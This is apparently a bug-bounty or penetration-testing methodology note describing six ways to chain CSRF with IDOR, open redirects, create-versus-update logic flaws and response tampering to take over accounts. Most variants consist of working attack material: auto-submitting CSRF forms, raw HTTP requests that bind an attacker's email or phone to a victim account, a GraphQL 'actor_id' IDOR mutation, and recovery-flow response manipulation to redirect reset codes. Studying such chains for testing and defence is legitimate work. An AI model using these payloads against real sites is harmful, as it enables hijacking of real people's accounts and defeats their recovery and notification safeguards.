# CSRF-Based Account Takeover Chains

## Overview

CSRF rarely ATO in isolation. High-impact when chained w/ IDOR, create-vs-update logic flaw, open redirect suppressing notifications, or response param manipulation. Six chain patterns.

## Indicators

- Secondary email/phone/recovery contact addable without re-authentication
- CSRF token validation conditional on state (e.g., whether email was previously seen)
- Confirmation/notification flows include `redirect_url` or equivalent
- Security question/account recovery has separate "create" and "update" code paths
- Contact import/phone linking accepts user/profile ID as client-supplied param
- Admin/partner portals have user management endpoints with different controls than main app
- Mobile app recovery flows return boolean flags controlling downstream behavior
- GraphQL mutations for email/phone confirmation accept `actor_id` to specify target account

---

## Variant 1: CSRF + Open Redirect — Silent Secondary Email Addition

**Bug 1 — Stateful CSRF Bypass:** App skips CSRF validation if submitted email was previously associated with any account. Attacker registers their email on throwaway account, reuses in CSRF payload without valid token.

**Bug 2 — Open Redirect in Confirmation Link:**
```
https://target.example.com/account/addEmail?email_ref=TOKEN&st=STATE&redirect_url=email_settings
```
Changing `redirect_url=home` redirects victim silently, suppressing "secondary email added" popup.

### Full Attack Flow

1. Register `attacker@evil.com` on throwaway account, then remove it — now "previously known."
2. Craft CSRF page (no token required):

```html
<html>
<body>
<form id="csrf" action="https://target.example.com/account/addEmail" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com" />
  <input type="hidden" name="redirect_url" value="home" />
</form>
<script>document.getElementById("csrf").submit();</script>
</body>
</html>
```

3. Victim visits while authenticated. Secondary email added silently.
4. Attacker triggers password reset to `attacker@evil.com` → full ATO.

---

## Variant 2: CSRF on Security Question Create vs Update

- "Update" flow requires current password; "create" flow does not.
- CSRF tokens present but not validated server-side.
- "Create" endpoint (`securityQAPage=true`) works against accounts with existing Q&A, bypassing password requirement.
- After overwriting Q&A → "Forgot Password" with known answer → ATO.

```http
POST /myprofile/editLogin HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

question=PET&answer=test1234&answer2=test1234&saveSubmit=Save+and+Continue&origin=loginAccount&requestor=accountSummary&loginPage=false&securityQAPage=true
```

```html
<form action="https://target.example.com/myprofile/editLogin" method="POST">
  <input type="hidden" name="question" value="PET" />
  <input type="hidden" name="answer" value="attacker123" />
  <input type="hidden" name="answer2" value="attacker123" />
  <input type="hidden" name="saveSubmit" value="Save&#32;and&#32;Continue" />
  <input type="hidden" name="origin" value="loginAccount" />
  <input type="hidden" name="requestor" value="accountSummary" />
  <input type="hidden" name="loginPage" value="false" />
  <input type="hidden" name="securityQAPage" value="true" />
</form>
```

---

## Variant 3: CSRF + IDOR on Contact Importer — Bind Attacker Phone to Victim Account

```html
<form method="POST" action="https://api.target.example.com/ajax/contactimporter/endpoint" id="csrf">
  <input type="hidden" name="profile_id" value="VICTIM_PROFILE_ID">
  <input type="hidden" name="phone" value="ATTACKER_PHONE_NUMBER">
</form>
<script>document.getElementById("csrf").submit();</script>
```

Once phone bound → "Forgot Password" via SMS → reset code to attacker's phone.

---

## Variant 4: IDOR on SMS Phone Binding — Hijack Recovery via Confirmation Step

IDOR in confirmation step. Attacker initiates phone linking on own account, modifies confirmation request:

```
POST /ajax/settings/mobile/confirm_phone
Host: target.example.com

profile_id=VICTIM_ID&code=CONFIRMATION_CODE
```

---

## Variant 5: IDOR in Notification System — Login Nonce Leak

```http
POST /mobile/settings/requirements/save/ HTTP/1.1
Host: api.target.example.com

name=anything&email=attacker@example.com&values[settings.users.userstablecontainer.user_id]=VICTIM_USER_ID
```

Notification email arrives at attacker with victim's primary email and potentially login nonce.

---

## Variant 6: GraphQL Email Confirmation Mutation + Response Parameter Manipulation to Bypass 2FA

**GraphQL bypass:**
```http
POST /graphql HTTP/2
Host: api.target.example.com

variables={"input":{"client_mutation_id":"7","actor_id":"<VICTIM_ACCOUNT_ID>","contactPoint":"<ATTACKER_EMAIL>","cuid":"<CUID>"}}&server_timestamps=true&doc_id=7719778831396560
```

**Recovery OTP redirection:** Intercept response, toggle `is_shared_phone_no_signal: false` → `true`. Next request includes `shared_phone_number` → set to attacker's phone.

```http
POST /recover_accounts HTTP/2
Host: api.target.example.com

q=<VICTIM_PHONE_NUMBER>
# Response: change "is_shared_phone_no_signal": false → true

POST /cuid_[VICTIM_CUID]/recovery_codes HTTP/2
Host: api.target.example.com

contactpoints=%5B%22%22%5D&device_id=<DEVICE_ID>&shared_phone_number=<ATTACKER_PHONE>&password_reset_cp_nonce_recovery_flow=shared_phone_no_signal_account_recovery&...
```

---

## Validation

1. **CSRF validity:** Confirm endpoint accepts requests without valid CSRF token.
2. **Notification suppression:** Confirm redirect param prevents victim from seeing notification.
3. **IDOR in binding:** Substitute victim's user/profile ID → 200 vs 403.
4. **Recovery path activation:** Confirm newly bound contact can trigger password reset.
5. **Response manipulation:** Toggle boolean flags in intercepted responses → observe behavior changes.
6. **GraphQL IDOR:** Test `actor_id` with different account's ID.

---

## Key Takeaways

- CSRF becomes critical when chained with weakness permanently altering account recovery paths.
- Stateful CSRF bypass (validation skipped based on app state) common and often undocumented.
- Open redirects in confirmation flows suppress victim notifications → high-value amplifiers.
- "Create" vs "update" code paths for same feature often have inconsistent auth requirements.
- Any contact binding accepting user/account ID as client param is IDOR candidate — test confirmation step separately from initiation.
- GraphQL mutations accepting `actor_id` to specify target account — always test for IDOR.
